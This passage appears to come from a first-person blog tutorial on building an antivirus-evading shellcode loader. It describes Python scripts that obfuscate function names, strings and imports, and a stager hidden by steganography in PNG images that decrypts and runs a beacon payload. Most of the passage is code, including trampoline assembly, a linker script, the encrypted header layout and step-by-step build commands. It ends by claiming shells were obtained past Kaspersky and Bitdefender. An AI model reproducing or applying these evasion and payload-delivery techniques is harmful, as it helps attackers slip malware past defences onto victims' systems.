This pillar is about removing all of that. After Pillar 7, `strings loader.exe` returns almost nothing useful.


## Three kinds of fingerprints

**Function names.** Compiled binaries keep symbol names unless they're stripped. A stripped binary still keeps them if the functions were `static` and the linker didn't need to expose them — but the names appear in the `.rodata` section for debugging and error messages. `fiber_sleep_mask` is a name a loader has.
**String literals.** Every `printf`, every `debug()`, every `snprintf`, every `strcmp` argument. These are stored in `.rodata` as plaintext
**The Import Address Table (IAT).** This is the PE file's list of which DLL functions the binary uses. Every loader uses `VirtualAlloc`, `VirtualProtect`, `CreateThreadpool` — that exact combination of imports is a signature by itself.

## The pipeline approach

imagine rewriting all of these by hand! it would be a literal hell

instead we will create several scripts that will safely do the changes for us.

```
pillar1_LSB.c       →  real code, real names, real strings
 ↓ renameA.py
pillar7_a.c         →  function names replaced with fn_XX
 ↓ 7b.py
pillar7_b.c         →  debug() removed, printf removed, LOADER_ env vars neutralized
 ↓ 7c.py
pillar7_c.c         →  string literals XOR-encrypted
 ↓ 7d.py
pillar7_d.c         →  imports replaced with runtime resolution
 ↓ 7e.py
pillar7_e.c         →  format strings + staging paths obfuscated
 ↓ gcc
loader.exe          →  compiled obfuscated binary
```

## Part 1 — renameA.py: function names

It replaces every function name in a hardcoded table with a generic numeric name:

```
RENAMES = {
    "noise":                 "fn_00",
    "rand_range":            "fn_01",
    "xor_with_prng":         "fn_02",
    ...
    "fill_mixed_decoy":      "fn_13",
    ...
    "fiber_sleep_mask":      "fn_47",
    ...
    "work_callback":         "fn_67",
    "execute_threadless":    "fn_68",
    ...
    "execute_shellcode":     "fn_7f",
}
```

i used numeric names instead cause i may wanted to debug the final code too so i wont get confused. you can use random names if you like!


The rename has to be careful. `resolve_ssn` is a function. `resolve_ssn_tartarus` is another function. A naive `src.replace("resolve_ssn", "fn_27")` would rename both, breaking the loader.

```
pat = re.compile(r'\b' + re.escape(old) + r'\b')
```

`\b` means "the boundary between a word character and a non-word character." So `resolve_ssn` matches only when it's not followed by another word character (`_`, letters, digits).


After the renames, the script splits the source into "outside strings" and "inside strings" one more time, then checks that **none** of the old names appear in the "outside strings" part. If any old name still shows up, it means that function was trapped in an apostrophe span and got skipped. The script prints a warning so you know which one.


## Part 2 — 7b.py: removing debug, printf, env vars

After renameA.py, function names are numbers. But the strings are still real:

```c
fn_55();  /* calls check_cpuid_brand internally */
if (!fn_51()) {
    debug("pillar5: chain disabled via LOADER_ANTIEMU_DISABLE");
    return 1;
}
```

The `debug(...)` call writes a string. The `getenv("LOADER_ANTIEMU_DISABLE")` call has a string argument. Both are in `.rodata`. Both are signatures.

## Part 3 — 7c.py: string obfuscation

After 7b.py, `debug()` calls are gone. But there are still real strings:

-   `"kernel32.dll"`, `"ntdll.dll"`, `"kernelbase.dll"` 
    
-   `"NtAllocateVirtualMemory"`, `"NtProtectVirtualMemory"`,
    
-   `"Microsoft Hv"` 
    
-   `"LSB1"` 
    

7c.py finds every string in a hardcoded target list, XORs it with a per-build key, and emits the result as a byte array. At runtime, the loader XORs the byte array again to recover the string. The string never appears in `.rodata`.


**7d.py — IAT obfuscation.** Every `VirtualAlloc` call is replaced with a function pointer `g_imports.p_VirtualAlloc`, resolved at startup by walking the PEB. The binary's import table ends up importing only the CRT functions needed to boot — no `VirtualAlloc`, no `CreateThreadpool`, no `VirtualProtect`.

**7e.py — format strings and staging paths.** All the `snprintf` format strings (`"%s\\%s.png"`, `"%s\\node_modules\\%s"`) and the node_modules staging path list are XOR-encrypted the same way 7c.py handles API names.


Running:

TIP: if you are using the original scripts with no changes make sure the very first script and our main loader source code is exactly the named specified in the RenameA.py source code

```bash
python renameA.py
python 7b.py
python 7c.py
python 7d.py
python 7e.py
```


you might be asking why you don't just use an obfuscation tool rather doing all of this? well you are right. but i wanted to do this cause this blog post is meant to learn you something and it can be a extra step before actually obfuscating source code. in this case if the actual source code is `deobfuscated` the main function names and strings are not visible again



# Pillar 7 (final) — The Stager Chain: Loading the Big Payload


very LSB carrier image can hold a bounded amount of data. A 2000×2000 PNG holds about 1.5 MB if we fill it 100%. At our 25% fill rate from Pillar 1, that's about 375 KB per carrier.

We could use more carriers. Ten PNGs at 375 KB each gives us 3.75 MB. Fifty PNGs gives us 18 MB. But its just a mistake to have this amount of files on your disk

## The solution: two-stage loading

Instead of putting the big payload in the PNG, we put a **small stager** in the PNG. The stager is maybe 4–5 KB — tiny compared to the big payload. It fits in a single carrier image with plenty of room to spare.

When the loader decodes the stager from the PNG and runs it, the stager's job is simple: **read a bigger file from disk, decrypt it, and run that instead**

```
PNG carrier (small, LSB-hidden)
    ↓ decode via stb_image
stager_enc.bin (~5 KB, encrypted)
    ↓ Builder decrypt
stager.bin (~4 KB, raw shellcode)
    ↓ loader runs it
stager reads asset.bin from CWD
    ↓ Builder decrypt
beacon.bin (any size, raw shellcode)
    ↓ stager jumps to it
beacon runs
```

## stager

It's a **shellcode function** that gets called by the loader's threadpool callback with a single argument — a pointer to a struct:

```c
typedef struct {
    const StagerApiTable *api;       /* pre-resolved Windows API pointers */
    void                 *result_page;  /* optional: for stage-2 to write to */
} StagerContext;
```

## `entry.S` trampoline

-   Saves the non-volatile registers (so the stager doesn't clobber what the caller was using)
    
-   Aligns the stack to a 16-byte boundary (required by the x64 ABI)
    
-   Calls `stager_main` with the argument in `rcx` (which is where Win64 puts the first argument)
    
-   Restores the registers and returns

```asm
    .intel_syntax noprefix
    .section .text.entry, "ax"
    .global entry_point

entry_point:
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    push rbp

    mov  rbx, rsp
    and  rsp, -16
    sub  rsp, 0x20

    call stager_main

    mov  rsp, rbx
    pop  rbp
    pop  r15
    pop  r14
    pop  r13
    pop  r12
    pop  rdi
    pop  rsi
    pop  rbx
    ret
   ```
   
## `stager.ld` linker script

The linker script tells `ld` how to build the final binary. Because we're building shellcode (not a PE executable), we need a custom layout:

```
ENTRY(entry_point)
SECTIONS
{
    . = 0x0;
    .text : ALIGN(16)
    {
        *(.text.entry)
        *(.text*)
        *(.rdata*)
        *(.data*)
        *(.rodata*)
    }
    /DISCARD/ : {
        *(.pdata)
        *(.xdata)
        *(.reloc)
        *(.reloc.*)
        *(.comment)
        *(.comment.*)
        *(.debug*)
        *(.eh_frame*)
        *(.note*)
        *(.drectve*)
    }
}
```
## `stager_main.c`

im not going to explain every line of its code in here. i will just give you an idea and you can analyze it if you want! the project is open source


-   **Open `asset.bin` from the current working directory**
    
-   **Read + decrypt** using the same Builder pipeline as PNG carriers
    
-   **Allocate an executable page** and copy the decrypted payload into it
    
-   **Jump to the payload** (it never returns)

```
Read 108-byte header:
  [0..3]    magic
  [4..7]    orig_size
  [8..11]   cipher_len
  [12..39]  seed1, seed2, seed3, seed4, seed5, seed6, seed7
  [40..55]  key1
  [56..71]  iv1
  [72..87]  key2
  [88..103] iv2
  [104..107] dummy_scramble

Decrypt:
  data = ciphertext
  xor_with_prng(data, seed7)
  aes_cbc_decrypt(key2, iv2, data) → tmp
  data = tmp
  xor_with_prng(data, seed4)
  aes_cbc_decrypt(key1, iv1, data) → tmp
  data = tmp
  xor_with_prng(data, seed1)
  return data[0..orig_size]
```

here is how to build the whole project

### Step 1 — build the trampoline



```
cd C:\Users\Datis\Desktop\Project evasion
gcc -c entry.S -o entry.o -fPIC -nostdlib -ffreestanding
```

### Step 2 — build the stager C code

```
gcc -c stager_main.c -o stager_main.o -fPIC -nostdlib -ffreestanding -Os
```

### Step 3 — link the stager

```
ld -T stager.ld -e entry_point -o stager.elf entry.o stager_main.o
```

### Step 4 — extract raw shellcode

```
objcopy -O binary -j .text stager.elf stager.bin
```

### Step 5 — encrypt with Builder

```
Builder.exe stager.bin stager_enc.bin 0
```

now you can use it in your `carrier.png` file or directly. all depends on you!

NOTE: The `0` is `junk_mb`, meaning no padding

### Step 6 — build the beacon

```
gcc -Os -fPIC -nostdlib -ffreestanding -fno-asynchronous-unwind-tables -c beacon.c -o beacon.o
ld -T stager.ld -e beacon_entry -o beacon.elf beacon.o
objcopy -O binary -j .text beacon.elf beacon.bin
```

### Step 7 — encrypt the beacon

```
Builder.exe beacon.bin asset.bin 0
```
Output `asset.bin`, which is what the stager will read from CWD.

### Step 8 — embed the stager in a PNG

```
python embed_lsb.py stager_enc.bin cover.png --prefix carrier
```

### Step 9 — build the loader

```
python renameA.py
python 7b.py
python 7c.py
python 7d.py
python 7e.py
gcc -O0 -s -fno-omit-frame-pointer -o pillar7_final.exe pillar7_e.c ^
    -lcrypt32 -lbcrypt -lntdll -lole32 -luser32
 ```
after that use the final loader to load the shell code!


some pictures to show that the loader successfully loaded shell codes and gived us a shell

![kasper](/assets/kasper.png)
![bitdefender](/assets/bitdefender.png)


Refrences:


https://jm33.me/some-notes-on-call-stack-spoofing.html#crystal-palace
https://dtsec.us/2023-09-15-StackSpoofin/
https://github.com/arsalanjabbari/Image-Steganography-LSB`
https://github.com/nothings/stb
https://github.com/klezVirus/SysWhispers3
https://github.com/JoasASantos/SysWhispers4
https://hamoon12345.github.io/posts/Loaders-on-Steroids/
https://github.com/hamoon12345/loaders/blob/main/threadless.c
